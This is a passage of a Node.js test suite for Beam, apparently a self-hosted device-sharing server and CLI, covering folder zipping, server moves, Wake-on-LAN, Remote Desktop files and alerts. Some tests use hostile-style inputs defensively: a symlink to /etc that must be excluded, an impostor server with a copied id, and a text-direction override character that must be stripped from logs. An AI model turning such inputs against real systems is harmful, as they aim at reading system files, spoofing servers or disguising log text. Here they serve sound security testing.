    const data = method === 8 ? zlib.inflateRawSync(raw) : Buffer.from(raw);
    assert.equal(data.length, size, `${name}: its size`);
    assert.equal(zlib.crc32(data), crc, `${name}: its CRC`);
    out.push({ name, method, data });
    at += 46 + nameLen + extraLen + commentLen;
  }
  return out;
}

test('1.5.0 CLI (audit 2026-10-11): a folder is sent as a .zip of it (pictures stored, the rest deflated, empty folders kept, links left out, the .zip removed)', async () => {
  const s = await startServer('cli150', 8791);
  try {
    const K = s.key;
    const base = `http://127.0.0.1:${s.port}`;
    const admin = app(K, 'cliadmin150', 'Admin');
    const home = homeDir('cli150');
    let r = await cli(['setup', `${base}/?key=${K}`, '--name', 'Pi'], { home });
    assert.equal(r.code, 0, r.out);
    const folder = path.join(home, 'Holiday');
    const jpg = crypto.randomBytes(50_000), log = Buffer.from('a line of a log\n'.repeat(12_000));
    fs.mkdirSync(path.join(folder, 'sub', 'deep'), { recursive: true });
    fs.mkdirSync(path.join(folder, 'empty'));
    fs.writeFileSync(path.join(folder, 'a.txt'), 'hello');
    fs.writeFileSync(path.join(folder, 'sub', 'b.jpg'), jpg);
    fs.writeFileSync(path.join(folder, 'sub', 'deep', 'c.log'), log);
    if (process.platform !== 'win32') fs.symlinkSync('/etc', path.join(folder, 'outside'));
    r = await cli(['send', folder], { home });
    assert.equal(r.code, 0, r.out);
    assert.match(r.out, /Sent Holiday\.zip/);
    if (process.platform !== 'win32') assert.match(r.out, /Left out of Holiday\.zip: 1 link/);
    const item = (await s.req('GET', '/api/items', { headers: admin })).json.items.find(i => i.name === 'Holiday.zip');
    assert.ok(item, 'it arrived');
    const zip = (await s.req('GET', `/api/file/${item.id}`, { headers: admin, raw: true })).body;
    const entries = readZip(zip);
    assert.deepEqual(entries.map(e => e.name), ['Holiday/a.txt', 'Holiday/empty/', 'Holiday/sub/b.jpg', 'Holiday/sub/deep/c.log']);
    const by = Object.fromEntries(entries.map(e => [e.name, e]));
    assert.equal(by['Holiday/a.txt'].data.toString(), 'hello');
    assert.deepEqual([by['Holiday/sub/b.jpg'].method, Buffer.compare(by['Holiday/sub/b.jpg'].data, jpg)], [0, 0], 'a picture stored as it is');
    assert.equal(by['Holiday/sub/deep/c.log'].method, 8, 'the rest deflated');
    assert.equal(Buffer.compare(by['Holiday/sub/deep/c.log'].data, log), 0);
    assert.ok(zip.length < log.length / 4 + jpg.length + 4096, `deflated for real (${zip.length} bytes)`);
    const made = process.platform === 'win32' ? path.join(os.tmpdir(), 'beam-outgoing') : path.join(home, '.cache', 'beam', 'outgoing');
    assert.deepEqual(fs.existsSync(made) ? fs.readdirSync(made).filter(n => n.startsWith('Holiday-')) : [], [], 'the .zip made for it is gone');
  } finally { await s.stop(); }
});

test('A21 CLI: follows a move only when the new server proves it holds the key', async () => {
  const old = await startServer('cli-move-old', 8792);
  let neu;
  let impostor;
  try {
    const K = old.key;
    const home = homeDir('cli3');
    let r = await cli(['setup', `http://127.0.0.1:${old.port}/?key=${K}`, '--name', 'Mover'], { home });
    assert.equal(r.code, 0, r.out);
    await cli(['devices'], { home });
    await sleep(300);
    fs.rmSync(path.join(TMP, 'cli-move-new'), { recursive: true, force: true });
    copyDir(old.data, path.join(TMP, 'cli-move-new', 'data'));
    neu = await startServer('cli-move-new', 8793, { keep: true });
    // an impostor with the same server id but not the key
    fs.rmSync(path.join(TMP, 'cli-imp'), { recursive: true, force: true });
    fs.mkdirSync(path.join(TMP, 'cli-imp', 'data'), { recursive: true });
    fs.copyFileSync(path.join(old.data, 'server-id'), path.join(TMP, 'cli-imp', 'data', 'server-id'));
    impostor = await startServer('cli-imp', 8796, { keep: true });
    await runNode(['moved-to', `http://127.0.0.1:${impostor.port}`, '--force'], serverEnv(8792, old.dir));
    r = await cli(['devices'], { home });
    assert.notEqual(r.code, 0);
    assert.equal(cliConfig(home).url, `http://127.0.0.1:${old.port}`, 'did not follow the impostor');
    // (audit X-1) one that answers with the id and an `api` too old to prove anything: still not followed
    const serverId = fs.readFileSync(path.join(old.data, 'server-id'), 'utf8').trim();
    const oldApi = http.createServer((req, res) => { res.writeHead(200, { 'Content-Type': 'application/json' }); res.end(JSON.stringify({ beam: true, serverId, api: 2 })); });
    await new Promise(ok => oldApi.listen(8797, '127.0.0.1', ok));
    try {
      await runNode(['moved-to', '--clear'], serverEnv(8792, old.dir));
      await runNode(['moved-to', 'http://127.0.0.1:8797', '--force'], serverEnv(8792, old.dir));
      r = await cli(['devices'], { home });
      assert.notEqual(r.code, 0);
      assert.equal(cliConfig(home).url, `http://127.0.0.1:${old.port}`, 'did not follow a server claiming an old api without the proof');
      assert.match(r.out, /answers with this Beam's id but can't prove it holds this sign-in/);
    } finally { oldApi.close(); }
    await runNode(['moved-to', '--clear'], serverEnv(8792, old.dir));
    await runNode(['moved-to', `http://127.0.0.1:${neu.port}`], serverEnv(8792, old.dir));
    r = await cli(['devices'], { home });
    assert.equal(r.code, 0, r.out);
    assert.equal(cliConfig(home).url, `http://127.0.0.1:${neu.port}`);
    assert.match(r.out, /Beam moved to/);
  } finally { await old.stop(); await neu?.stop(); await impostor?.stop(); }
});

// ---------------------------------------------------------------- quick wins (1.3): status, ring, wake, Remote Desktop, alerts

const MAC1 = '0a:1b:2c:3d:4e:5f';
const MAC2 = '0A-1B-2C-3D-4E-60';

test('QW-A: device status is stored, shown without MAC addresses, and validated', async () => {
  const ts = await fakeTailscale({ peers: [{ name: 'gaming-pc', ips: ['100.64.50.1', 'fd7a:115c:a1e0::50:1'], dns: 'gaming-pc.tail1234.ts.net.' }] });
  const s = await startServer('qw-status', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    const K = s.key;
    const v13 = { 'X-Beam-App-Version': '1.3.0' };
    const pc = app(K, 'gamingpc001', 'Gaming PC', 'windows', { ...from('100.64.50.1'), ...v13 });
    const phone = app(K, 'phone000001', 'Pixel', 'android', { ...from('100.64.50.2'), ...v13 });
    await s.req('GET', '/api/me', { headers: phone });
    const ev = await openEvents(s.port, phone);
    await ev.wait('hello');
    const put = body => s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify(body) });
    let r = await put({ battery: { level: 80, charging: true }, storage: { free: 200e9, total: 500e9 }, os: 'Windows 11 Pro 24H2', macs: [MAC1, MAC2], remoteDesktop: true });
    assert.equal(r.status, 204, r.body);
    const devs = (await s.req('GET', '/api/devices', { headers: phone })).json.devices;
    const d = devs.find(x => x.id === 'gamingpc001');
    assert.deepEqual(d.status.battery, { level: 80, charging: true });
    assert.equal(d.status.os, 'Windows 11 Pro 24H2');
    assert.ok(d.status.at > 0);
    assert.equal(d.status.macs, undefined);
    // (1.17: + Tailscale's own view of the machine: the fake says nothing about Online or a key expiry)
    assert.deepEqual(d.tailscale, { name: 'gaming-pc', dns: 'gaming-pc.tail1234.ts.net', ip: '100.64.50.1', online: false, keyExpiry: null });
    assert.deepEqual(d.can, { ring: true, wake: true, remoteDesktop: true, remoteControl: false, log: false, apps: false, files: false, files2: false, write: false, commands: false, collect: false });
    assert.deepEqual(devs.find(x => x.id === 'phone000001').can, { ring: true, wake: false, remoteDesktop: false, remoteControl: false, log: false, apps: false, files: false, files2: false, commands: false, collect: false });
    // a partial report keeps the rest; null clears a field
    r = await put({ battery: null });
    assert.equal(r.status, 204);
    const after = (await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(x => x.id === 'gamingpc001');
    assert.equal(after.status.battery, undefined);
    assert.equal(after.status.os, 'Windows 11 Pro 24H2');
    // (1.30.1, the review's M28) a PC whose Windows prompts (UAC) show on its normal screen says so; the others see it
    assert.ok((await s.req('GET', '/api/info', { headers: phone })).json.features.includes('uac-status'));
    assert.equal(after.status.uacOnScreen, undefined);
    assert.equal((await put({ uacOnScreen: true })).status, 204);
    assert.equal((await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(x => x.id === 'gamingpc001').status.uacOnScreen, true);
    // (1.38, Windows 1.30, the 2026-11-21 audit's RD2) how Remote Desktop's picture is set up there: what was set, only
    assert.ok((await s.req('GET', '/api/info', { headers: phone })).json.features.includes('rdp-graphics'));
    assert.equal((await put({ rdpGraphics: { gpu: true, avc444: false, fps: 60 } })).status, 204);
    const rdpOf = async () => (await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(x => x.id === 'gamingpc001').status.rdpGraphics;
    assert.deepEqual(await rdpOf(), { gpu: true, avc444: false, fps: 60 });
    assert.equal((await put({ rdpGraphics: {} })).status, 204, 'nothing set: an empty report');
    assert.deepEqual(await rdpOf(), {});
    assert.equal((await put({ rdpGraphics: null })).status, 204, 'Remote Desktop turned off there');
    assert.equal(await rdpOf(), undefined);
    // MAC addresses never leave the server, in any form
    const macRe = /0a[:-]?1b[:-]?2c|0A[:-]?1B[:-]?2C/i;
    await sleep(400);
    for (const route of ['/api/devices', '/api/me', '/api/info', '/api/settings', '/api/items', '/api/alerts', '/api/logs?lines=500']) {
      const body = (await s.req('GET', route, { headers: phone })).body;
      assert.doesNotMatch(body, macRe, route);
    }
    assert.ok(ev.events.some(e => e.event === 'devices' && e.data.devices.some(x => x.id === 'gamingpc001' && x.status)));
    assert.doesNotMatch(JSON.stringify(ev.events), macRe, 'event stream');
    assert.match(s.out, /Gaming PC reports its status: Windows 11 Pro 24H2; battery 80% \(charging\);/);
    // validation
    for (const bad of [
      { nope: 1 }, { battery: { level: 150, charging: false } }, { battery: { level: 50, charging: 'yes' } }, { battery: { level: 50, extra: 1 } },
      { storage: { free: 10, total: 5 } }, { storage: { free: -1, total: 5 } }, { os: 'x'.repeat(61) }, { os: '' },
      { macs: ['not a mac'] }, { macs: ['ff:ff:ff:ff:ff:ff'] }, { macs: ['01:00:5e:00:00:01'] }, { macs: Array(9).fill(MAC1) }, { remoteDesktop: 'on' },
      { update: 'failed' }, { update: { version: 'soon', problem: 'x' } }, { update: { version: '1.6.3', problem: ' ' } },
      { update: { version: '1.6.3', problem: 'p'.repeat(301) } }, { update: { version: '1.6.3', problem: 'p', extra: 1 } },
      { uacOnScreen: 'yes' },
      { rdpGraphics: true }, { rdpGraphics: { gpu: 1 } }, { rdpGraphics: { fps: 0 } }, { rdpGraphics: { fps: 61 } }, { rdpGraphics: { fps: 30.5 } },
      { rdpGraphics: { gpu: true, extra: true } }, { rdpGraphics: [] },
    ]) {
      assert.equal((await put(bad)).status, 400, JSON.stringify(bad));
    }
    assert.equal((await s.req('PUT', '/api/devices/me/status', { headers: json({ Authorization: `Bearer ${K}` }), body: '{}' })).status, 400, 'needs a device id');
    // (1.6.2) An app update that didn't install: in the log once (again only if it changes), in the device list, gone
    // once that version runs there.
    const problem = 'Android blocked the update (INSTALL_FAILED_VERIFICATION_FAILURE: ‮unverified).';
    for (let i = 0; i < 2; i++) assert.equal((await put({ update: { version: '1.6.3', problem } })).status, 204);
    assert.equal((s.out.match(/Gaming PC couldn't install Beam 1\.6\.3: Android blocked the update \(INSTALL_FAILED_VERIFICATION_FAILURE: unverified\)\./g) || []).length, 1, 'logged once, without direction marks');
    const pcNow = async () => (await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(x => x.id === 'gamingpc001');
    assert.deepEqual((await pcNow()).status.update, { version: '1.6.3', problem: 'Android blocked the update (INSTALL_FAILED_VERIFICATION_FAILURE: unverified).' });
    await s.req('GET', '/api/me', { headers: { ...pc, 'X-Beam-App-Version': '1.6.2' } });
    assert.ok((await pcNow()).status.update, 'still there while an older version runs');
    await s.req('GET', '/api/me', { headers: { ...pc, 'X-Beam-App-Version': '1.6.3' } });
    assert.equal((await pcNow()).status.update, undefined, 'gone once 1.6.3 runs');
    ev.close();
  } finally { await s.stop(); await ts.close(); }
});

test('QW-B: ring reaches every client, only for devices that can ring', async () => {
  const s = await startServer('qw-ring', 8791);
  try {
    const K = s.key;
    const desk = app(K, 'desktop0001', 'Desktop', 'windows', from('100.64.60.1'));
    const phone = app(K, 'phone000001', 'Robin Phone', 'android', { ...from('100.64.60.2'), 'X-Beam-App-Version': '1.3.0' });
    await s.req('GET', '/api/me', { headers: desk });
    const ev = await openEvents(s.port, phone);
    await ev.wait('hello');
    let r = await s.req('POST', '/api/devices/phone000001/ring', { headers: desk });
    assert.equal(r.status, 202);
    assert.equal(r.json.online, true);
    const ring = await ev.wait('ring', d => d.device === 'phone000001' && !d.stop);
    assert.equal(ring.data.by, 'Desktop');
    assert.ok(ring.data.at > 0);
    r = await post(s, '/api/devices/phone000001/ring', { stop: true }, desk);
    assert.equal(r.status, 202);
    await ev.wait('ring', d => d.device === 'phone000001' && d.stop === true);
    assert.match(s.out, /Desktop rang Robin Phone/);
    assert.match(s.out, /Desktop stopped Robin Phone ringing/);
    assert.equal((await s.req('POST', '/api/devices/nosuchdevice1/ring', { headers: desk })).status, 404);
    assert.equal((await post(s, '/api/devices/phone000001/ring', { loud: true }, desk)).status, 400);
    await s.req('GET', '/api/me', { headers: { ...cookie(K, 'webonly0001', { 'X-Beam-Platform': 'web' }), ...from('100.64.60.9') } });
    assert.equal((await s.req('POST', '/api/devices/webonly0001/ring', { headers: desk })).status, 409, 'a browser can’t ring');
    // Ringing needs the 1.3 apps: an unknown or older version can't ring (it would ignore the event)
    let machine = 0; // each on its own machine, so the reinstall rule doesn't merge them
    const ringable = async (id, version) => {
      await s.req('GET', '/api/me', { headers: app(K, id, id, 'android', { ...from(`100.64.61.${++machine}`), ...(version && { 'X-Beam-App-Version': version }) }) });
      return (await s.req('GET', '/api/devices', { headers: desk })).json.devices.find(d => d.id === id).can.ring;
    };
    assert.equal(await ringable('noversion01'), false, 'unknown version');
    assert.equal(await ringable('oldphone001', '1.2.1'), false, '1.2.1');
    assert.equal(await ringable('newphone001', '1.10.0'), true, '1.10.0 (compared as numbers)');
    assert.equal(await ringable('betaphone01', '1.3.0-beta'), true, '1.3.0-beta');
    const refused = await s.req('POST', '/api/devices/oldphone001/ring', { headers: desk });
    assert.equal(refused.status, 409);
    assert.match(refused.json.error, /needs the Beam app 1\.3\.0 or later/);
    ev.close();
    await sleep(300);
    r = await s.req('POST', '/api/devices/phone000001/ring', { headers: desk });
    assert.equal(r.json.online, false);
  } finally { await s.stop(); }
});

test('QW-C: Wake-on-LAN sends magic packets for every adapter (to a test listener) and never reveals the MACs', async () => {
  const dgram = require('node:dgram');
  const listener = dgram.createSocket('udp4');
  const packets = [];
  listener.on('message', msg => packets.push(msg));
  await new Promise(r => listener.bind(8798, '127.0.0.1', r));
  const s = await startServer('qw-wake', 8791, { env: { BEAM_WOL_TARGETS: '127.0.0.1:8798' } });
  try {
    const K = s.key;
    const pc = app(K, 'officepc001', 'Office PC', 'windows', { 'X-Beam-Device-Key': deviceKey() }); // (2026-11-05: a PC's own app)
    const phone = app(K, 'phone000001', 'Pixel', 'android', from('100.64.70.2'));
    await s.req('GET', '/api/me', { headers: phone });
    await s.req('GET', '/api/me', { headers: pc });
    let r = await s.req('POST', '/api/devices/officepc001/wake', { headers: phone });
    assert.equal(r.status, 409, 'no adapters known yet');
    await s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify({ macs: [MAC1, MAC2] }) });
    r = await s.req('POST', '/api/devices/officepc001/wake', { headers: phone });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(r.json, { sent: 6, macs: 2, relays: [] }, 'two adapters × one target × three rounds');
    assert.doesNotMatch(r.body, /0a:1b/i);
    await waitFor(() => packets.length >= 6);
    const expect = mac => Buffer.concat([Buffer.alloc(6, 0xff), ...Array(16).fill(Buffer.from(mac.split(/[:-]/).map(h => parseInt(h, 16))))]);
    assert.ok(packets.some(p => p.equals(expect(MAC1))) && packets.some(p => p.equals(expect(MAC2))), 'real magic packets');
    assert.match(s.out, /sent Wake-on-LAN to Office PC \(2 network adapters, 6 packets\)/);
    assert.equal((await s.req('POST', '/api/devices/nosuchdevice1/wake', { headers: phone })).status, 404);
  } finally { await s.stop(); await new Promise(r => listener.close(r)); }
});

test('1.24 Wake-on-LAN through Beam for Linux: a connected Beam for Linux 1.3 sends the magic packets on its own network too (no older one, no other app)', async () => {
  const packets = [];
  const listener = require('node:dgram').createSocket('udp4');
  listener.on('message', msg => packets.push(msg));
  await new Promise(r => listener.bind(8797, '127.0.0.1', r));
  const s = await startServer('wakerelay', 8793);
  const runs = [];
  const streams = [];
  try {
    const K = s.key;
    const pc = app(K, 'officepc001', 'Office PC', 'windows', { 'X-Beam-Device-Key': deviceKey() }); // (2026-11-05: a PC's own app)
    const phone = app(K, 'phone000001', 'Pixel', 'android', from('100.64.70.2'));
    await s.req('GET', '/api/me', { headers: phone });
    await s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify({ macs: [MAC1, MAC2] }) });
    const oldPi = await openEvents(s.port, app(K, 'oldpi000001', 'Old Pi', 'linux', { 'X-Beam-App-Version': '1.2.1' }));
    const otherPc = await openEvents(s.port, app(K, 'otherpc0001', 'Other PC', 'windows', { 'X-Beam-App-Version': '1.17.2' }));
    streams.push(oldPi, otherPc);

    // A real Beam for Linux 1.3 (cli/beam.js agent), its magic packets to the test's port.
    const home = homeDir('wakerelay');
    const root = path.join(TMP, 'wakerelay-root');
    fs.rmSync(root, { recursive: true, force: true });
    for (const [f, text] of Object.entries({ 'etc/os-release': 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nID=debian\n', 'etc/machine-id': '0123456789abcdef0123456789abcdef\n' })) {
      fs.mkdirSync(path.dirname(path.join(root, f)), { recursive: true });
      fs.writeFileSync(path.join(root, f), text);
    }
    let r = await cli(['setup', `http://127.0.0.1:${s.port}/?key=${s.key}`, '--name', 'Office Pi'], { home, env: { BEAM_APP: 'linux' } });
    assert.equal(r.code, 0, r.out);
    const { deviceId: piId } = cliConfig(home);
    const agentEnv = cleanEnv({ HOME: home, USERPROFILE: home, XDG_STATE_HOME: path.join(home, '.local', 'state'), BEAM_TEST_LINUX_ROOT: root, BEAM_TEST_THROTTLED: 'throttled=0x0',
      BEAM_TEST_AGENT_PAUSE: '100', BEAM_WOL_TARGETS: '127.0.0.1:8797' });
    const child = spawn(process.execPath, [path.join(ROOT, 'cli', 'beam.js'), 'agent', '--no-copy', '--no-notify'], { env: agentEnv, stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true });
    children.add(child);
    const agent = { child, out: '' };
    child.stdout.on('data', d => { agent.out += d; });
    child.stderr.on('data', d => { agent.out += d; });
    child.on('exit', () => children.delete(child));
    runs.push(agent);
    await waitFor(async () => (await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(d => d.id === piId)?.online, 15000, 200);

    r = await s.req('POST', '/api/devices/officepc001/wake', { headers: phone });
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(r.json, { sent: 6, macs: 2, relays: ['Office Pi'] }, 'the server’s own packets, and through the Pi');
    assert.match(s.out, /Pixel sent Wake-on-LAN to Office PC \(2 network adapters, 6 packets; also through Office Pi\)/);
    await waitFor(() => packets.length >= 6, 8000);
    const expect = mac => Buffer.concat([Buffer.alloc(6, 0xff), ...Array(16).fill(Buffer.from(mac.split(/[:-]/).map(h => parseInt(h, 16))))]);
    assert.ok(packets.some(p => p.equals(expect(MAC1))) && packets.some(p => p.equals(expect(MAC2))), 'real magic packets from the Pi');
    await waitFor(() => /Sent Wake-on-LAN for Office PC on this computer's network \(Pixel asked; 6 packets\)/.test(agent.out), 5000);
    await sleep(300);
    assert.ok(![oldPi, otherPc].some(e => e.events.some(ev => ev.event === 'wake-relay')), 'not to an older Beam for Linux, nor to another app');
    // (Beam for Linux 1.6, the review's M22) Asked again at once: the Pi doesn't send it again within 30 seconds.
    const before = packets.length;
    r = await s.req('POST', '/api/devices/officepc001/wake', { headers: phone });
    assert.equal(r.status, 200, r.body);
    await waitFor(() => /Didn't send Wake-on-LAN for Office PC again: sent less than 30 seconds ago/.test(agent.out), 5000);
    await sleep(800);
    assert.equal(packets.length, before, 'no more packets from the Pi');
  } finally {
    for (const e of streams) e.close();
    for (const run of runs) try { run.child.kill(); } catch {}
    await s.stop();
    await new Promise(r => listener.close(r));
  }
});

test('QW-D: a Remote Desktop file for a Windows PC with a Tailscale address', async () => {
  const ts = await fakeTailscale({ peers: [
    { name: 'work-pc', ips: ['100.64.80.1', 'fd7a:115c:a1e0::80:1'], dns: 'work-pc.tail1234.ts.net.' },
    { name: 'nodns', ips: ['100.64.80.3'], dns: '' },
  ] });
  const s = await startServer('qw-rdp', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    const K = s.key;
    const pc = app(K, 'workpc00001', 'Work PC', 'windows', from('100.64.80.1'));
    const other = app(K, 'nodnspc0001', 'No DNS PC', 'windows', from('100.64.80.3'));
    const lan = app(K, 'lanpc000001', 'LAN PC', 'windows', from('192.168.1.20'));
    for (const h of [pc, other, lan]) await s.req('PUT', '/api/devices/me/status', { headers: json(h), body: JSON.stringify({ remoteDesktop: true }) });
    let r = await s.req('GET', '/api/devices/workpc00001/remote-desktop.rdp', { headers: app(K, 'phone000001', 'Pixel', 'android') });
    assert.equal(r.status, 200);
    assert.equal(r.headers['content-type'], 'application/x-rdp');
    assert.match(r.headers['content-disposition'], /attachment; filename="Work PC\.rdp"/);
    // (1.38, the 2026-11-21 audit's RD1) reconnects by itself, follows the window's size, detects the network, the clipboard on
    assert.equal(r.body, ['full address:s:work-pc.tail1234.ts.net', 'prompt for credentials:i:1', 'screen mode id:i:2',
      'autoreconnection enabled:i:1', 'dynamic resolution:i:1', 'smart sizing:i:0', 'networkautodetect:i:1', 'bandwidthautodetect:i:1',
      'connection type:i:7', 'redirectclipboard:i:1', ''].join('\r\n'));
    r = await s.req('GET', '/api/devices/nodnspc0001/remote-desktop.rdp', { headers: app(K, 'phone000001') });
    assert.match(r.body, /^full address:s:100\.64\.80\.3\r\n/, 'falls back to the Tailscale address');
    assert.equal((await s.req('GET', '/api/devices/lanpc000001/remote-desktop.rdp', { headers: app(K, 'phone000001') })).status, 404, 'no address known');
    const devs = (await s.req('GET', '/api/devices', { headers: app(K, 'phone000001') })).json.devices;
    assert.equal(devs.find(d => d.id === 'workpc00001').can.remoteDesktop, true);
    assert.equal(devs.find(d => d.id === 'lanpc000001').can.remoteDesktop, false);
  } finally { await s.stop(); await ts.close(); }
});

test('QW-E: battery and storage alerts fire once and re-arm; settings; alerts.json; ntfy', async () => {
  const pushed = [];
  const ntfy = http.createServer((req, res) => {
    let body = '';
    req.on('data', d => { body += d; });
    req.on('end', () => { pushed.push(JSON.parse(body)); res.end('{}'); });
  });
  await new Promise(r => ntfy.listen(8797, '127.0.0.1', r));
  const roomy = `${500 * 1024 ** 3},${1000 * 1024 ** 3}`; // no server-disk alert, whatever the real disk holds
  const s = await startServer('qw-alerts', 8791, { env: { BEAM_NTFY: 'http://127.0.0.1:8797/beam-test-topic', BEAM_TEST_DISK: roomy } });
  try {
    const K = s.key;
    const phone = app(K, 'phone000001', 'Robin Phone', 'android', from('100.64.90.2'));
    const desk = app(K, 'desktop0001', 'Desktop', 'windows', from('100.64.90.1'));
    await s.req('GET', '/api/me', { headers: desk });
    const ev = await openEvents(s.port, desk);
    await ev.wait('hello');
    const status = body => s.req('PUT', '/api/devices/me/status', { headers: json(phone), body: JSON.stringify(body) });
    const count = kind => ev.events.filter(e => e.event === 'alert' && e.data.kind === kind).length;
    await status({ battery: { level: 40, charging: false } });
    await status({ battery: { level: 15, charging: false } });
    const first = await ev.wait('alert', d => d.kind === 'battery');
    assert.equal(first.data.device, 'phone000001');
    assert.equal(first.data.level, 'warn');
    assert.match(first.data.text, /Robin Phone's battery is at 15%/);
    await status({ battery: { level: 12, charging: false } });
    await status({ battery: { level: 20, charging: false } });
    await sleep(200);
    assert.equal(count('battery'), 1, 'once until it recovers');
    await status({ battery: { level: 20, charging: true } }); // charging re-arms
    await status({ battery: { level: 10, charging: false } });
    await waitFor(() => count('battery') === 2);
    // storage: under max(2 GB, 5 %) once; more than that + 20 % re-arms
    const GB = 1024 ** 3;
    await status({ storage: { free: 1.5 * GB, total: 32 * GB } });
    await ev.wait('alert', d => d.kind === 'storage' && /running out of storage/.test(d.text));
    await status({ storage: { free: 2.2 * GB, total: 32 * GB } });
    await status({ storage: { free: 1.9 * GB, total: 32 * GB } });
    await sleep(200);
    assert.equal(count('storage'), 1);
    await status({ storage: { free: 3 * GB, total: 32 * GB } });
    await status({ storage: { free: 1 * GB, total: 32 * GB } });
    await waitFor(() => count('storage') === 2);
    // listed, saved, pushed
    const listed = (await s.req('GET', '/api/alerts', { headers: desk })).json.alerts;
    assert.equal(listed.length, 4);
    assert.equal(listed[0].kind, 'storage', 'newest first');
    await waitFor(() => pushed.length >= 4);
    assert.equal(pushed[0].topic, 'beam-test-topic');
    assert.match(pushed.map(p => p.message).join('\n'), /Robin Phone's battery is at 15%/);
    await sleep(300);
    assert.equal(JSON.parse(fs.readFileSync(path.join(s.data, 'alerts.json'), 'utf8')).length, 4);
    // settings
    let r = await s.req('GET', '/api/settings', { headers: desk });
    assert.deepEqual(r.json.alerts, { battery: true, storage: true, serverDisk: true, tailscaleKey: true, powerLoss: true, setup: true, hardware: true, down: true, health: true, problems: true, offline: [] });
    r = await s.req('PATCH', '/api/settings', { headers: json(desk), body: JSON.stringify({ alerts: { battery: false } }) });
    assert.equal(r.status, 200);
    assert.deepEqual(r.json.alerts, { battery: false, storage: true, serverDisk: true, tailscaleKey: true, powerLoss: true, setup: true, hardware: true, down: true, health: true, problems: true, offline: [] }, 'partial changes keep the rest');
    for (const bad of [{ alerts: { battery: 'no' } }, { alerts: { nope: true } }, { alerts: { offline: 'phone' } }, { alerts: [] }]) {
      assert.equal((await s.req('PATCH', '/api/settings', { headers: json(desk), body: JSON.stringify(bad) })).status, 400, JSON.stringify(bad));
    }
    await status({ battery: { level: 60, charging: false } });
    await status({ battery: { level: 5, charging: false } });
    await sleep(300);
    assert.equal(count('battery'), 2, 'turned off: no alert');
    assert.match(s.out, /Robin Phone's battery is at 5%/, 'but the crossing is still logged');
    ev.close();
  } finally { await s.stop(); await new Promise(r => ntfy.close(r)); }
});

test('QW-E: offline and back-online alerts for watched devices; the server disk alert', async () => {
  const s = await startServer('qw-offline', 8791, { env: { BEAM_TEST_DISK: `${2 * 1024 ** 3},${100 * 1024 ** 3}` } });
  try {
    const K = s.key;
    const desk = app(K, 'desktop0001', 'Desktop', 'windows', from('100.64.91.1'));
    const laptop = app(K, 'laptop00001', 'Laptop', 'windows', from('100.64.91.3'));
    await s.req('GET', '/api/me', { headers: laptop });
    const ev = await openEvents(s.port, desk);
    await ev.wait('hello');
    // The first check runs 200 ms after start, maybe before this stream connected, so read the saved list
    const diskAlerts = async () => (await s.req('GET', '/api/alerts', { headers: desk })).json.alerts.filter(a => a.kind === 'serverDisk');
    const [disk] = await waitFor(async () => { const found = await diskAlerts(); return found.length && found; }, 5000);
    assert.equal(disk.device, null);
    assert.match(disk.text, /almost full: 2\.0 GB free/);
    await sleep(1500);
    assert.equal((await diskAlerts()).length, 1, 'at most every 12 hours');
    let r = await s.req('PATCH', '/api/settings', { headers: json(desk), body: JSON.stringify({ alerts: { offline: ['laptop00001'] } }) });
    assert.deepEqual(r.json.alerts.offline, ['laptop00001']);
    const lap = await openEvents(s.port, laptop);
    await lap.wait('hello');
    await sleep(200);
    lap.close();
    const off = await ev.wait('alert', d => d.kind === 'offline' && d.device === 'laptop00001', 6000);
    assert.equal(off.data.level, 'warn');
    assert.match(off.data.text, /Laptop has been offline for/);
    const back = await openEvents(s.port, laptop);
    await back.wait('hello');
    const on = await ev.wait('alert', d => d.kind === 'online' && d.device === 'laptop00001', 6000);
    assert.equal(on.data.level, 'info');
    assert.match(on.data.text, /Laptop is back online/);
    // a short drop is not reported
    back.close();
    const again = await openEvents(s.port, laptop);
    await again.wait('hello');
    await sleep(2000);
    assert.equal(ev.events.filter(e => e.event === 'alert' && e.data.kind === 'offline').length, 1);
    again.close();
    ev.close();
  } finally { await s.stop(); }
});

test('1.17 Connections: each machine’s path and a test, Tailscale’s view on the devices, key expiry alerts, and why a watched device is offline', async () => {
  const DAY = 86400e3;
  const inDays = n => new Date(Date.now() + n * DAY - 60e3).toISOString(); // (a minute short: "in 10 days", not 11)
  const selfExpiry = inDays(10);
  const ts = await fakeTailscale({
    self: ['100.64.17.1'], selfInfo: { KeyExpiry: selfExpiry },
    peers: [
      { name: 'shop-desktop', ips: ['100.64.17.2'], info: { Online: true, Active: true, CurAddr: '10.20.30.40:41641', Relay: 'nyc', KeyExpiry: '2099-03-29T13:37:47Z' } },
      { name: 'pixel', ips: ['100.64.17.3'], info: { Online: true, Active: false, CurAddr: '', Relay: 'nyc', KeyExpiry: inDays(2) } },
      { name: 'camera-desktop', ips: ['100.64.17.4'], info: { Online: false, LastSeen: new Date(Date.now() - 3600e3).toISOString() } },
      { name: 'robin-laptop', ips: ['100.64.17.5'], info: { Online: true, Active: true, CurAddr: '203.0.113.7:41641', Relay: 'tor' } },
    ],
    pings: { '100.64.17.3': [{ LatencySeconds: 0.12, DERPRegionID: 1, DERPRegionCode: 'nyc' }, { LatencySeconds: 0.051, Endpoint: '198.51.100.27:14600' }] },
  });
  const s = await startServer('conn117', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    const K = s.key;
    const laptop = app(K, 'laptop00017', 'Robin Laptop', 'windows', from('100.64.17.5'));
    const shop = app(K, 'shopdesk017', 'Shop Desktop', 'windows', from('100.64.17.2'));
    const phone = app(K, 'pixelphone1', 'Robin Phone', 'android', from('100.64.17.3'));
    const camera = app(K, 'cameradesk1', 'Office Desktop', 'windows', from('100.64.17.4'));
    const server = app(K, 'serverpc001', 'Desktop', 'windows', from('100.64.17.1'));
